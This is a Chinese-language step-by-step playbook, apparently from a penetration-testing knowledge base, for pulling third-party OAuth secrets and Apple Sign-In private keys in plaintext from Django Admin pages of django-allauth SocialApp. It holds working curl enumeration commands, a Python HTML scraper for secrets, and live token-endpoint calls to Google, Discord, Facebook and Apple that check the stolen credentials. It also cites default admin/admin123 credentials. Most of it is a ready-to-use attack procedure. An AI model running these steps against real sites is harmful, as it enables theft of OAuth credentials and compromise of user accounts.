# Django Admin SocialApp 明文导出第三方 OAuth 凭据（可复现手册）

django-allauth 的 SocialApp（provider / client_id / secret / key / settings）在 Django Admin 里以普通表单字段渲染，
change 页的 **HTML 源码** 就带有完整的 secret 与 Apple Sign-In 的 ES256 私钥 JSON。
拿到 admin 会话（含默认口令 admin/admin123 这类弱口令）之后，这是最省事的第三方 OAuth 凭据获取点，不需要连数据库。

## 1. 前置条件
- 已有 Django admin staff/superuser 会话：POST /admin/login/ 返回 302 Location: /admin/，GET /admin/ 200 且含 "Welcome, admin"。
  （默认超管口令与完整登录脚本见知识库条目 `django_admin_default_admin123_takeover`，同目标同资产。）
- 站点装了 django-allauth（或 fork），且 socialaccount.SocialApp 在 admin 注册。
- 执行机不要走系统代理：`curl --noproxy '*'`；python `requests.Session().trust_env = False`。
- 只有 view 权限也可能看到 readonly 回显，不一定要 change 权限。

## 2. 枚举 SocialApp
```bash
B=https://<PREVIEW_HOST>          # 换目标只改这行
JAR=admin.jar                     # 由登录步骤产生

# 2.1 列表页。?all= 很重要：admin 默认按 current Site 过滤，?all= 才显示全部站点绑定
curl -sS --noproxy '*' -b "$JAR" -o socialapp_list.html \
  "$B/admin/socialaccount/socialapp/?all="
grep -oE '/admin/socialaccount/socialapp/[0-9]+/change/' socialapp_list.html | sort -u
# 判据：200；行数 = 已配置 provider 数；每个 provider 一条 change 链接

# 2.2 列表被 site 过滤/无 list 权限时，直接猜 id（通常从 1 起，小整数）
for i in 1 2 3 4 5; do
  curl -sS --noproxy '*' -b "$JAR" -o "socialapp_$i.html" \
    -w "id=$i %{http_code} %{size_download}B\n" \
    "$B/admin/socialaccount/socialapp/$i/change/?_changelist_filters=all%3D"
done
```

## 3. 从 HTML 源码抠凭据（不要看渲染效果，要看源码）
字段名（django-allauth SocialApp）：
- `provider` / `name` / `client_id`
- `secret`   —— 即使页面渲染成 password 输入框，`value="..."` 属性里仍是明文
- `key`      —— Apple 的 Key ID
- `settings` —— `<textarea name="settings"> {...JSON...} </textarea>`，Apple 的 `certificate_key` 私钥在这里

```bash
python3 - <<'EOF'
import re, glob, html, json
def get(t, name):
    m = re.search(r'<textarea[^>]*name="%s"[^>]*>(.*?)</textarea>' % name, t, re.S)
    if m: return html.unescape(m.group(1)).strip()
    m = re.search(r'name="%s"[^>]*?value="([^"]*)"' % name, t, re.S)
    return html.unescape(m.group(1)) if m else None

for f in sorted(glob.glob('socialapp_*.html')):
    t = open(f, encoding='utf-8', errors='ignore').read()
    print('==', f)
    for k in ('provider', 'name', 'client_id', 'key', 'secret', 'settings'):
        v = get(t, k)
        if v:
            print(f'  {k} = {v[:160]}')   # 只打前缀，避免私钥/secret 上屏
    s = get(t, 'settings')
    if s and s.startswith('{'):
        try:
            j = json.loads(s)
            print('  settings keys:', list(j.keys()))
            if 'certificate_key' in j:
                print('  certificate_key 行数:', j['certificate_key'].count('\n') + 1)
        except Exception as e:
            print('  settings json parse fail:', e)
EOF
```

提取出的真实值**不要落库/上屏**，只在受控环境使用与轮换。

## 4. 判据（三条中成立两条即认定）
1. change 页返回 200，且源码里 `client_id` / `secret` 有非空 `value`；
2. `settings` textarea 能 `json.loads`，含 `certificate_key` 且以 `-----BEGIN PRIVATE KEY-----` 开头（Apple）；
3. GET `/admin/sites/site/` 能看到该 SocialApp 绑定的 site domain，确认凭据归属哪个品牌/站点。

## 4.5 凭据有效性验证：三分法 + 生产同源（必做，否则只是"读到了"）

后台能读到 ≠ 凭据可用。用「真 secret + 假 code」「随机 secret + 假 code」两组对照，
看错误码落 `invalid_grant`（凭据有效、code 无效）还是 `invalid_client`（凭据无效）：

| provider | 端点 | 真 secret（假 code） | 随机 secret 对照 |
|---|---|---|---|
| Google | `POST https://oauth2.googleapis.com/token` | 400 `{"error":"invalid_grant"}` | 401 `{"error":"invalid_client","error_description":"The provided client secret is invalid."}` |
| Discord | `POST https://discord.com/api/v10/oauth2/token` | 400 `{"error":"invalid_grant","error_description":"Invalid \"code\" in request."}` | 401 `{"error":"invalid_client"}` |
| Facebook | `GET https://graph.facebook.com/v19.0/oauth/access_token?grant_type=client_credentials` | **200** `{"access_token":"<APPID>|<SECRET>","token_type":"bearer"}` | 400 `{"error":{"message":"Error validating client secret.","code":1}}` |
| Apple | `POST https://appleid.apple.com/auth/token` | 需先本地签 client_secret JWT；假 code → `invalid_grant` | JWT/密钥不对 → `invalid_client` |

```bash
CID='<CLIENT_ID>'; CS='<CLIENT_SECRET>'; RURI='https://<主域>/accounts/google/login/callback/'

# Google：真 secret + 假 code
curl -sS --noproxy '*' -o g1.json -w 'google real=%{http_code}\n' \
  -X POST https://oauth2.googleapis.com/token \
  -d "grant_type=authorization_code" -d "code=4/0Afakefakefake" \
  -d "client_id=$CID" -d "client_secret=$CS" -d "redirect_uri=$RURI"
# 对照：随机 secret
curl -sS --noproxy '*' -o g2.json -w 'google rand=%{http_code}\n' \
  -X POST https://oauth2.googleapis.com/token \
  -d "grant_type=authorization_code" -d "code=4/0Afakefakefake" \
  -d "client_id=$CID" -d "client_secret=not_the_secret_$$" -d "redirect_uri=$RURI"

# Discord 同理，端点换成 https://discord.com/api/v10/oauth2/token，redirect_uri 换成 discord callback

# Facebook：唯一不需要受害者 code 就能判活的一发（会回显含 secret 的 token，别上屏）
curl -sS --noproxy '*' -G 'https://graph.facebook.com/v19.0/oauth/access_token' \
  --data-urlencode "client_id=$FB_APPID" --data-urlencode "client_secret=$FB_SECRET" \
  --data-urlencode "grant_type=client_credentials"
```

**坑点（最容易误判成"凭据无效"）：**
- `redirect_uri` 必须与线上注册值**逐字节一致**——直接从生产 `/accounts/<provider>/login/` 的 302 `Location` 里抄。
  不一致会得到 `redirect_uri_mismatch` / `invalid_request`，与 secret 对错无关。
- Google 对「有效 secret + 未注册 redirect_uri」也可能先报 redirect 错误；先固定 redirect_uri 再判 secret。
- Apple 必须先本地验签：JWT header `alg=ES256,kid=<Key ID>`、payload `iss=<Team ID>,sub=<Services ID>,aud=https://appleid.apple.com`；
  格式/签名错都回 `invalid_client`，别据此判定私钥报废。私钥可用 `cryptography` 加载（P-256，256bit）自证完整性。

**生产同源确认**（证明这套凭据就是线上玩家登录用的那份，而不是测试 app）：
```bash
for p in google apple facebook discord; do
  curl -sS --noproxy '*' -o /dev/null -D - "https://<主域>/accounts/$p/login/?process=login" \
    | grep -i '^location:'
done
# 判据：302 到第三方 authorize，URL 里的 client_id 与后台 change 页读到的完全一致
```

## 5. 拿到之后能做什么（授权测试边界内）
- **Apple Sign-In**（Services ID + ES256 私钥 + Key ID + Team ID）：本地用私钥签 JWT 当 `client_secret`，
  调 `https://appleid.apple.com/auth/token` 换 access/id token，或 `/auth/revoke` 撤销 refresh token。
  Apple 私钥泄露不可逆、长期有效，属必须轮换项。
- **Google**（client_id + `GOCSPX-` 前缀 secret）：OAuth code→token 交换、refresh token 换新 token（需已授权用户/已有 code）。
- **Facebook**（app secret）：可直接换 app access_token（client_credentials，200 即凭据有效），
  另可算 `appsecret_proof`、调试 token、读 app 级 Graph 数据。
- **Discord**（client secret）：OAuth2 code→token 交换，配合已泄露的 code/redirect 使用。
- 多品牌共用一套 SSO 时，泄露面 = 所有绑定 site 的登录面；用 `/admin/sites/site/` 列全域名再评估。

**实际利用面（重要，别夸大）**：只有 secret 没有授权码，**不能**凭空生成任意玩家的 user token。
需要拿到任一玩家的一次性 `code`（约 60s 有效、单次使用），且必须配同 `redirect_uri`。
即实际是「具备 code 拦截能力（中间人/日志/Referer 泄露）后的 OTA 原语」，不是无条件的 ATO。
未取得 code 时，唯一可直接拿到的东西是 Facebook 的 app access_token。

## 6. 失败/踩坑
| 现象 | 原因 | 处置 |
|---|---|---|
| 列表 0 行，但直连 change id 有内容 | admin 按 current Site 过滤 | 加 `?all=` |
| change 页 200 但 secret 为空 | 该 provider 用 settings JSON 存（Apple 常见），或 secret 由环境变量注入未落库 | 查 settings / 查 env、配置中心 |
| 302 → `/admin/login/?next=...` | 会话过期 / csrftoken 丢失 | 重新登录，cookie 与 csrftoken 同 jar |
| 404 | socialaccount 未安装 / 模型未在 admin 注册 / 无任何权限 | 放弃该路径 |
| 页面上显示 `********` | 只是渲染，其实现明在 HTML | 一定 grep 源码里的 `value="..."` |
| 字段是加密 CharField | 自定义加密存储 | admin 回显的是解密值或掩码；改从 DB/配置中心取 |
| token 端点回 `invalid_request` / `redirect_uri_mismatch` | redirect_uri 与注册值不符，判不出 secret 对错 | 从生产 302 抄准确 redirect_uri 重试 |
| 拿 secret 直接打 callback 回 401 / "Sign In Issue" | 无会话，allauth `state` 校验生效，且 code 一次性 | 正常现象；说明必须真拿到玩家 code 才能兑换 |

## 7. 判定边界
后台能读到 SSO 凭据 ≠ 已接管第三方账号。只有实际调用对应 token 端点、并做随机 secret 对照，
拿到 `invalid_grant`（或 Facebook 200 app token）才能记为"凭据可用"。
本条证明了"明文可读 + 凭据有效 + 与生产同源"三件事；
但未取得任何玩家授权码/会话，因此**不等于**已完成账号接管，资金面是否可达需另找商户号/签名材料并跟踪下发落地状态。
